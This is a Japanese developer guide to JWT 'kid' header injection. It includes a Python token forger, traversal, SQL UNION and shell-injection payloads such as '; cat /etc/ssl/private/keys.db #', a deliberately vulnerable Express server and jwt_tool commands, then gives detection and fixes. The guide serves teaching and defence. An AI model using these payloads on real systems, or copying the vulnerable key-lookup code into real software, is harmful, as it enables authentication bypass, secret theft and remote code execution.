---
title: JWT "kid" ヘッダーパラメータインジェクション
description: 開発者向けのJWT kidヘッダーパラメータインジェクションの脆弱性ガイド——攻撃者が制御するキーIDによってパストラバーサル、SQLインジェクション、コマンドインジェクション、アルゴリズム混同が可能になり、検証を通過するトークンを偽造する仕組みと、検出および緩和策を解説します。
created: 2026-08-09
tags:
  - security
  - jwt
  - injection
  - authentication
  - web-security
  - cryptography
status: stable
---

# JWT "kid" ヘッダーパラメータインジェクション

JSON Web Token (JWT) は、base64url エンコードされた署名付きコンテナであり、**ヘッダー**、**ペイロード**、**署名**の3つの部分から構成されます。ヘッダーはトークンに関するメタデータを保持し、最も重要なのは署名アルゴリズム (`alg`) と、オプションの**キーID** (`kid`) です。`kid` パラメータは、一連の鍵のうちどの鍵を使って署名を検証すべきかを検証者に伝えるためのものです。

`kid` フィールドが機能するのは、サーバーがそれを**検索ヒントとして信頼**しているからです。検証鍵を取得するために、アプリケーションが攻撃者制御の `kid` をファイルシステムパス、SQLクエリ、シェルコマンドに直接渡すと、攻撃者はサーバーに攻撃者が選んだ鍵素材を使用させ、検証を通過するトークンを偽造できます。

このページでは、この脆弱性を説明し、実際のエクスプロイトコードを紹介し、具体的な修正方法を示します。

---

## 概要

| 属性 | 詳細 |
|---|---|
| **根本原因** | 検証鍵の解決や取得に使用される、未検証の `kid` ヘッダー値 |
| **影響** | 完全な認証バイパス、権限昇格、鍵情報漏えい、リモートコード実行（コマンドインジェクション経由） |
| **主なCWE** | [CWE-347](https://cwe.mitre.org/data/definitions/347.html) 暗号署名の不適切な検証、[CWE-73](https://cwe.mitre.org/data/definitions/73.html) パストラバーサル、[CWE-89](https://cwe.mitre.org/data/definitions/89.html) SQLインジェクション、[CWE-78](https://cwe.mitre.org/data/definitions/78.html) OSコマンドインジェクション |
| **深刻度** | 高〜重大 |
| **バグが存在する場所** | 鍵を解決するアプリケーションのグルーコード — JWTライブラリ自体は通常 `kid` を解決しない |
| **最初に広く文書化された時期** | 2015〜2016年頃、`alg` 混同の研究（例: Tim McLean の "Critical vulnerabilities in JSON Web Token libraries"）と同時期 |

---

## `kid` とは何か、なぜ危険なのか

[RFC 7515 (§4.1.4)](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4) では、`kid` は JWS の保護に使用された鍵を識別する「ヒント」です。典型的なヘッダーは次のようになります:

```json
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "key-2025-01"
}
```

トークンは、ドット区切りの3つのbase64urlセグメントとして送信されます:

```
 ┌───────────── Header ──────────────┐ ┌────────── Payload ──────────┐ ┌───── Signature ─────┐
 │ {                                 │ │ {                           │ │                     │
 │   "alg": "HS256",                 │ │   "sub":  "admin",          │ │ HMAC-SHA256(        │
 │   "typ": "JWT",                   │ │   "role": "admin",          │ │   header.payload,   │
 │   "kid": "<attacker-controlled>"  │ │   "iat":  1754697600        │ │   <resolved key>    │
 │ }                                 │ │ }                           │ │ )                   │
 └───────────────────────────────────┘ └─────────────────────────────┘ └─────────────────────┘
 eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uL2Rldi9udWxsIn0.eyJzdWIiOiJhZG1pbiJ9.4t2s9...
```

攻撃者にとって興味深い点は、次の2つの事実です:

1. **ヘッダーは誰にも署名されていません。** ヘッダーは署名検証**より前**に読み取られるため、攻撃者は `kid` を任意の文字列（パス区切り文字、スペース、単一引用符、シェルメタ文字）に設定できます。base64urlエンコーディングは、デコードされたJSONコンテンツをまったく制限しません。
2. **サーバーは、トークンが正当かどうかを知る前に `kid` を処理します。** 鍵の検索が先に行われ、検証はその後に行われます。

このバグはJWTライブラリにあるのではありません。`jsonwebtoken` (Node.js)、`PyJWT`、`jjwt` などのライブラリは、正しい鍵を*あなた*が提供することを前提としています。この脆弱性は、`kid` を鍵にマッピングするコードに現れます。

---

## なぜ重要なのか

- **完全な認証バイパス。** 攻撃者は自己署名トークンを提示し、サーバーはそれを `admin`、`root`、その他任意のIDの有効なセッションとして受け入れます。
- **ユーザーの操作は不要。** 攻撃者が鍵の解決方法を知っている（または推測できる）場合、攻撃は完全にオフラインで実行できます。
- **鍵素材の漏えい。** パストラバーサルやコマンドインジェクションにより、サーバーから秘密鍵（`/etc/ssl/private/...`、アプリケーションシークレット）を読み取ることができます。
- **`alg` 混同との連鎖。** 非対称RSA鍵を使用するサーバーでも、*公開*鍵をHMACシークレットとして使う対称HMACにダウングレードできます。
- **ログに残らない。** 検証の失敗と成功は通常のトラフィックと区別がつかないため、追加しない限り、第二要素や異常は存在しません。

---

## 攻撃の構造

攻撃は常に同じ形を取ります:

```
 Attacker
   │
   │ 1. Forge JWT: set a malicious kid and an HS256 (or downgraded) alg,
   │    then sign with the key material the server will derive.
   ▼
┌───────────────────────────────┐
│ Header                        │
│ {                             │
│   "alg": "HS256",             │
│   "kid": "../../../../dev/    │
│           null"               │   ← path traversal
│ }                             │
└───────────────────────────────┘
   │
   │ 2. Server resolves verification key using kid
   ▼
┌───────────────────────────────┐
│ Key resolution                │
│ fs.readFileSync("keys/" +     │
│                kid)           │
│   → reads /dev/null (empty)   │
└───────────────────────────────┘
   │
   │ 3. Signature checked with derived key
   ▼
┌───────────────────────────────┐
│ HMAC-SHA256(token, "")  ✓     │
└───────────────────────────────┘
   │
   │ 4. Token accepted → authenticated as admin
   ▼
 Authentication bypass
```

具体的には、攻撃者が実行する手順は次のとおりです:

1. ターゲットから*任意の*トークンを取得する（または公開されたJWT形式をデコードするだけでもよい。ヘッダー形式は文書化されている）。
2. 悪意のある `kid` と、通常は `"alg": "HS256"` を含む新しいヘッダーを作成する。
3. サーバーが導出するシークレットでトークンに署名する:
   - `kid` が `/dev/null` を指す場合は空文字列、
   - `alg` 混同を悪用する場合は公開鍵ファイルのバイト列、
   - `kid` がSQLに `UNION SELECT` を注入する場合は攻撃者が選んだ文字列、
   - サーバーが `kid` を実行する場合はシェルコマンドの出力。
4. トークンを送信する。サーバーは悪意のある `kid` を使って鍵を解決し、導出された鍵で署名を検証し、トークンを受け入れる。

---

## 攻撃の亜種

### 1. パストラバーサル → 空鍵偽造 (`/dev/null`)

最も有名な亜種です。サーバーが `kid` からファイルシステムパスを構築します:

```javascript
// VULNERABLE: kid is concatenated into a filesystem path.
const fs = require('fs');
const KEY_DIR = '/opt/app/keys';

function resolveKey(kid) {
  return fs.readFileSync(KEY_DIR + '/' + kid);
}
```

攻撃者は次のように送信します:

```
kid = "../../../../../../dev/null"
```

サーバーは `/opt/app/keys/../../../../../../dev/null` を `/dev/null` に解決し、**空のファイル**を読み取り、**空のHMACシークレット**を使って署名を検証します。空の鍵で署名するのは簡単です:

```python
#!/usr/bin/env python3
"""Forge a JWT for the /dev/null empty-key attack."""
import base64
import hashlib
import hmac
import json


def b64url(data: bytes) -> bytes:
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def forge(kid: str, claims: dict, secret: bytes) -> str:
    header = {"alg": "HS256", "typ": "JWT", "kid": kid}
    signing_input = (
        b64url(json.dumps(header).encode())
        + b"."
        + b64url(json.dumps(claims).encode())
    )
    sig = b64url(hmac.new(secret, signing_input, hashlib.sha256).digest())
    return (signing_input + b"." + sig).decode()


if __name__ == "__main__":
    token = forge(
        kid="../../../../../../dev/null",
        claims={"sub": "admin", "role": "admin", "iat": 1754697600},
        secret=b"",  # /dev/null is empty; HMAC with an empty key
    )
    print(token)
```

注記:

- `path.join()` / `path.resolve()` は、ベースパスが絶対パスの場合には**役に立ちません**。正規化により `..` セグメントはファイルシステムのルートまで畳み込まれるため、`path.join('/opt/app/keys', '../../../../dev/null')` でも `/dev/null` に到達します。これを修正できるのは、明示的な包含チェックだけです。
- 空のファイルだけでなく、*既知の*ファイルコンテンツも同様に使用できます。攻撃者がファイルのバイト列を予測または取得できる場合、そのバイト列がHMACシークレットになります。PEMファイルは公開されているため、一般的なターゲットです。

### 2. SQLインジェクション → 攻撃者が選択したシークレット

一部のアプリケーションは鍵素材をデータベースに保存し、`kid` で検索します:

```python
# VULNERABLE: kid is interpolated into a SQL statement.
import sqlite3

DB = "keys.db"

def resolve_key(kid):
    conn = sqlite3.connect(DB)
    cur = conn.cursor()
    cur.execute(f"SELECT key_material FROM keys WHERE kid = '{kid}'")
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

攻撃者は次のように送信します:

```
kid = "' UNION SELECT 'attacker-supplied-secret' -- "
```

サーバーは次を実行します:

```sql
SELECT key_material FROM keys WHERE kid = '' UNION SELECT 'attacker-supplied-secret' -- '
```

このクエリは攻撃者のリテラルを鍵素材として返すため、攻撃者はそれで署名します:

```python
import jwt

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    "attacker-supplied-secret",          # returned by the injected UNION SELECT
    algorithm="HS256",
    headers={"kid": "' UNION SELECT 'attacker-supplied-secret' -- "},
)
```

注記:

- 正確な引用符とコメント構文はデータベースによって異なります (`-- ` は SQLite、PostgreSQL、MySQL で動作し、`/*` は MySQL でも動作します)。ターゲットのデータベース方言でテストしてください。
- 修正方法はあらゆるSQLインジェクションと同じで、パラメータ化クエリを使用し、文字列補間を決して使わないことです。

### 3. コマンドインジェクション → RCE / 任意ファイル読み取り

サーバーが鍵ファイルを取得するためにシェルを起動する場合:

```javascript
// VULNERABLE: kid is interpolated into a shell command.
const { execSync } = require('child_process');

function resolveKey(kid) {
  const output = execSync(`cat /opt/app/keys/${kid}`).toString();
  return output.trim();
}
```

攻撃者はパスの外に脱出して任意のコマンドを実行できます:

```
kid = "; whoami #"
```

サーバーは次を実行します:

```sh
cat /opt/app/keys/; whoami #
```

`cat` は偽のパスで失敗し、`whoami` が出力されるため、攻撃者はコマンド実行プリミティブを獲得します。さらに、攻撃者はサーバーの秘密鍵素材を読み取ることができます:

```
kid = "; cat /etc/ssl/private/keys.db #"
```

注記:

- ここでのコマンドインジェクションは通常、**リモートコード実行**または**ファイル漏えい**のデモに使われます。これは単なる署名偽造よりも強力なプリミティブです。
- シェルメタ文字はbase64urlエンコーディングを通過しても残るため、`;`、`$`、`` ` ``、`&`、`|`、`#` はデコードされたヘッダーにそのまま到達します。

### 4. アルゴリズム混同 (`kid` + `alg`)

`kid` 攻撃は、古典的な**アルゴリズム混同**の弱点と組み合わせられることがよくあります。サーバーは通常RSA公開鍵で検証しますが、検証呼び出しが誤って `HS256` を許可している場合です。攻撃者は `kid` に*公開*鍵ファイルの名前を設定し、公開鍵の*バイト列*をHMACシークレットとして署名します。

```javascript
// VULNERABLE: asymmetric key file loaded into a symmetric algorithm.
const jwt = require('jsonwebtoken');
const fs = require('fs');

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });
  // Public key file selected by kid...
  const key = fs.readFileSync('/opt/app/keys/' + header.kid + '.pem');
  // ...and HS256 is allowed alongside RS256 — the confusion.
  return jwt.verify(token, key, { algorithms: ['RS256', 'HS256'] });
}
```

攻撃:

```python
import jwt

# RSA public keys are, by design, public. The attacker can read them.
public_key = open("public.pem", "rb").read()

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    public_key,               # public key bytes used as an HMAC secret
    algorithm="HS256",
    headers={"kid": "public"},  # resolves to public.pem on the server
)
```

サーバーは `public.pem` を読み込み、そのPEMバイト列をHMACシークレットとして解釈し、許可されたアルゴリズムリストに `HS256` が含まれているため、攻撃者のトークンを検証します。この正確な種類のバグは、2015年にTim McLeanによって文書化され、複数の人気JWTライブラリで見つかりました。

---

## 完全な脆弱なサーバー（パストラバーサル）

この攻撃をローカルで再現するための、最小限の壊れた検証器です:

```javascript
// server.js — DO NOT USE. Deliberately vulnerable JWT verifier.
const express = require('express');
const fs = require('fs');
const path = require('path');
const jwt = require('jsonwebtoken');

const app = express();
app.use(express.json());

const KEY_DIR = path.join(__dirname, 'keys');

function resolveKey(kid) {
  // VULNERABLE: kid is concatenated into a filesystem path.
  return fs.readFileSync(KEY_DIR + '/' + kid);
}

app.post('/api/session', (req, res) => {
  const token = req.body.token;
  const header = jwt.decode(token, { complete: true }).header;

  try {
    const secret = resolveKey(header.kid);
    const payload = jwt.verify(token, secret, { algorithms: ['HS256'] });
    res.json({ ok: true, user: payload.sub, role: payload.role });
  } catch (err) {
    res.status(401).json({ ok: false, error: 'invalid token' });
  }
});

app.listen(3000);
```

エクスプロイト:

```bash
# 1. Start the server with a keys/ directory containing some key file.
mkdir -p keys && echo "legacy-secret" > keys/legacy.pem
node server.js &

# 2. Capture any existing token (or craft a dummy one), then tamper:
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""

# 3. Present the forged token:
curl -X POST http://localhost:3000/api/session \
  -H 'Content-Type: application/json' \
  -d '{"token":"<forged-jwt>"}'
```

`keys/` がサーバーの隣にある場合、パス `keys/../../../../../../dev/null` はプロジェクトディレクトリの外へ登り、`/dev/null` に到達します。サーバーは0バイトを読み取り、空文字列のHMAC署名が一致します。

---

## 検出とテスト

### 手動テスト

1. トークンをデコードしてヘッダーを検査する: サーバーは任意の `kid` を反映または受け入れますか?
2. 次の各 `kid` 値を持つトークンを送信し、動作を観察します:
   - `../../../../../../etc/passwd` — パストラバーサル（タイミング、エラー、検証結果の変化に注目）
   - `' UNION SELECT 'pwned' -- ` — SQLインジェクション（`pwned` で署名）
   - `; sleep 5 #` — コマンドインジェクション（5秒の遅延に注目）
   - 既知の公開鍵ファイル名と `alg: HS256` の組み合わせ — アルゴリズム混同。
3. 攻撃者が選択したクレームを含む200応答が返れば、バイパスが確定します。

### ツール

**jwt_tool** — エコシステム: Python 3.x / CLI。ヘッダーの改ざんと再署名を自動化します:

```bash
git clone https://github.com/ticarpi/jwt_tool
cd jwt_tool
python3 -m pip install -r requirements.txt
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""
```

その他のオプション: Burp Suiteの**JWT Editor**拡張機能と、Web Security AcademyのPortSwigger**JWT authentication bypass via `kid` header path traversal**ラボ。

### 静的解析

コードベースで危険なシンクに流れる `kid` を検索します:

```bash
grep -RniE --include='*.js' --include='*.py' --include='*.java' 'kid' . \
  | grep -iE 'readfile|createquer|execute|exec|spawn|query'
```

`kid` がパス、SQL文字列、シェルコマンドに連結されている箇所はすべて検出対象です。ベースパスが絶対パスの場合、`path.join` と `path.resolve` は*自動的に安全ではない*ことに注意してください。

---

## 修正と緩和策

### 1. レジストリ / 許可リスト（推奨）

攻撃者の入力から動的に鍵を解決しないでください。`kid` をサーバーが選択した不透明な識別子とした、`kid` → 鍵オブジェクトの明示的なマップを維持してください:

```javascript
const jwt = require('jsonwebtoken');
const fs = require('fs');

// The ONLY place keys are resolved from.
// kid values are opaque strings chosen by the server, not by the client.
const keyRegistry = new Map([
  ['key-2025-01', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-01.pem') }],
  ['key-2025-02', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-02.pem') }],
]);

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });

  const entry = keyRegistry.get(header.kid);
  if (!entry) {
    throw new Error('Unknown key id');
  }
  if (entry.alg !== header.alg) {
    throw new Error('Algorithm mismatch for key id');
  }

  return jwt.verify(token, entry.key, { algorithms: [entry.alg] });
}
```

マップが契約です。未知の `kid` → 拒否。ファイルシステム、SQL、シェルは一切関与しません。

### 2. パラメータ化クエリ（データベースがどうしても必要な場合）

本当に鍵素材をデータベースに保存する必要がある場合は、最低でもパラメータ化クエリを使用してください:

```python
import sqlite3

def resolve_key(kid):
    conn = sqlite3.connect("keys.db")
    cur = conn.cursor()
    # SAFE: kid is bound as data, never parsed as SQL syntax.
    cur.execute("SELECT key_material FROM keys WHERE kid = ?", (kid,))
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

パラメータ化によってインジェクションは修正されますが、**信頼の問題は修正されません**。攻撃者は依然として有効なIDを列挙できます。レジストリパターンと組み合わせて、サーバー発行の不透明なIDのみを保存し、未知のIDはエラーとして扱ってください。

### 3. 多層防御としての入力検証

許可リストを使う場合でも、あらゆる検索の*前*に `kid` を検証します:

```python
import re

KID_RE = re.compile(r"^[a-zA-Z0-9-]{1,64}$")

def resolve_key(kid):
    if not KID_RE.fullmatch(kid or ""):
        raise ValueError("invalid kid")
    # ...lookup in registry / parameterized query...
```

形式検証だけでは完全な修正にはなりません（形式が正しいUUIDでも機密行を指定できる可能性があります）が、パストラバーサルとコマンドインジェクションの亜種を完全に排除でき、追加も簡単です。

### 4. アルゴリズムの固定

- 各鍵とともに期待されるアルゴリズムを保存し、不一致を拒否します（上記のレジストリ例を参照）。
- 非対称鍵を使用する検証器では、許可リストに `HS256` を決して含めないでください。`algorithms` 配列はセキュリティ制御であり、利便性のための機能ではありません。
- 曖昧さを拒否します。鍵エントリが `RS256` を示している場合、その `kid` に対して `alg: HS256` を主張するトークンは必ず失敗させます。

### 5. より安全な鍵配布 (JWKS)

再デプロイなしで鍵のローテーションが必要な場合は、JWKSエンドポイントから鍵を提供し、強化されたクライアントで取得します:

```javascript
const jwksClient = require('jwks-rsa');

const client = jwksClient({
  jwksUri: 'https://auth.example.com/.well-known/jwks.json', // hardcoded, trusted
});

function getKey(header, callback) {
  // client does NOT accept an arbitrary URL from the token header.
  client.getSigningKey(header.kid, (err, key) => {
    callback(err, key.getPublicKey());
  });
}

jwt.verify(token, getKey, { algorithms: ['RS256'] });
```

`jwksUri` をハードコードし、`jku` ヘッダーを決して信頼せず、TLSを使用し、`algorithms: ['RS256']`（または意図した非対称アルゴリズムのセット）に固定します。

### 6. クレームセット全体の検証

鍵の処理はJWTセキュリティの半分に過ぎません。署名検証後は常に `exp`、`nbf`、`iss`、`aud` を検証し、手作りのチェックではなくライブラリの組み込み検証を使用してください。

---

## トレードオフ

| アプローチ | セキュリティ | 運用コスト | 備考 |
|---|---|---|---|
| 静的レジストリ / 許可リスト | 最良 | 低 | 鍵ローテーション時の手動ステップが必要。`kid` のセットはアプリとともにバージョン管理される |
| DBバックのルックアップ（パラメータ化） | 良好 | 中 | 認証パスにデータベース依存が加わる。不透明なサーバー発行IDが依然として必要 |
| 形式検証のみ | 単独では弱い | 低 | パス/コマンド系の亜種は防ぐが、SQLiやID列挙は防げない |
| JWKSエンドポイント | 中〜良好 | 中〜高 | 再デプロイなしのローテーションが可能。`jku`/SSRF面、キャッシュ、アルゴリズム固定に注意 |
| 共有シークレットHMAC (HS*) | マルチパーティには不適切 | 低 | シークレットの保有者は誰でもトークンを発行できる。非対称アルゴリズムを推奨 |

レジストリ方式は、ローテーション時にデプロイ構成の変更が必要です。ほとんどのシステムで現実的な妥協案は、**`kid` 値の許可リスト**を設定に保存し、各値を鍵参照にマッピングすることです。これにより、`kid` がファイルシステムパス、SQLステートメント、シェルコマンドに触れることはありません。

---

## ベストプラクティスチェックリスト

- [ ] **JWTヘッダー全体**を信頼できない入力として扱う — `kid`、`jku`、`jwk`、`x5u`、`x5c` を含む。
- [ ] `kid` をファイルシステムパス、SQL文字列、シェルコマンド、URLに決して連結しない。
- [ ] 鍵は、不透明なサーバー発行IDをキーとするサーバー側レジストリからのみ解決する。
- [ ] デフォルト鍵にフォールバックせず、未知の `kid` 値を拒否する。
- [ ] 多層防御として `kid` の形式（例: UUID または `^[A-Za-z0-9-]{1,64}$`）を検証する。
- [ ] 鍵ごとにアルゴリズムを固定し、非対称鍵に対して対称アルゴリズムを決して許可しない。
- [ ] 署名検証後に `exp`、`nbf`、`iss`、`aud` を検証する。
- [ ] マルチパーティのものには非対称アルゴリズム (`RS256`、`ES256`、`EdDSA`) を使用する。HS* が本当に必要な場合は、HMACシークレットを高エントロピーに保ち、ローテーションする。
- [ ] 繰り返される検証失敗と予期しない `kid` 値の監視を追加する。

---

## 関連するヘッダーパラメータ攻撃

`kid` だけが悪用され得るヘッダーパラメータではありません:

| ヘッダー | 攻撃 | 備考 |
|---|---|---|
| `kid` | パストラバーサル、SQLi、コマンドインジェクション、アルゴリズム混同 | このページで説明 |
| `jku` | SSRF / 攻撃者ホストのJWKS取得 | URLを許可リストに対して検証する。任意のURLを取得しない |
| `jwk` | 埋め込まれた攻撃者鍵 | アプリケーションが本当に必要としない限り、トークン内の鍵を拒否する |
| `x5u` / `x5c` | 攻撃者提供のX.509チェーン / SSRF | CAを固定し、証明書チェーンを信頼されたルートに対して検証する |
| `alg` | アルゴリズム混同 / `none` | 常に明示的な `algorithms` 許可リストを渡す |

---

## 参考文献

- RFC 7515 — JSON Web Signature (JWS): [`kid` の定義](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4)
- Tim McLean、[Critical vulnerabilities in JSON Web Token libraries](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/) (2015)
- OWASP、[JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- PortSwigger Web Security Academy、[JWT attacks](https://portswigger.net/web-security/jwt) — `kid` パストラバーサルラボを含む
- ticarpi、[jwt_tool](https://github.com/ticarpi/jwt_tool) — JWTテストツールキット

---

## まとめ

JWT `kid` ヘッダーパラメータインジェクションは、攻撃者が制御するヘッダーフィールドを信頼された鍵選択プリミティブとして扱うコードによって引き起こされる、重大度の高い認証欠陥です。それが供給する対象 — ファイルシステムパス、SQLのWHERE句、シェルコマンド、アルゴリズムの決定 — はすべて偽造プリミティブになります。修正は明確に述べるのも実装するのも簡単です。**`kid` をパス、ステートメント、コマンドに一切関与させず、鍵はアルゴリズムを固定したサーバー側レジストリからのみ解決してください。**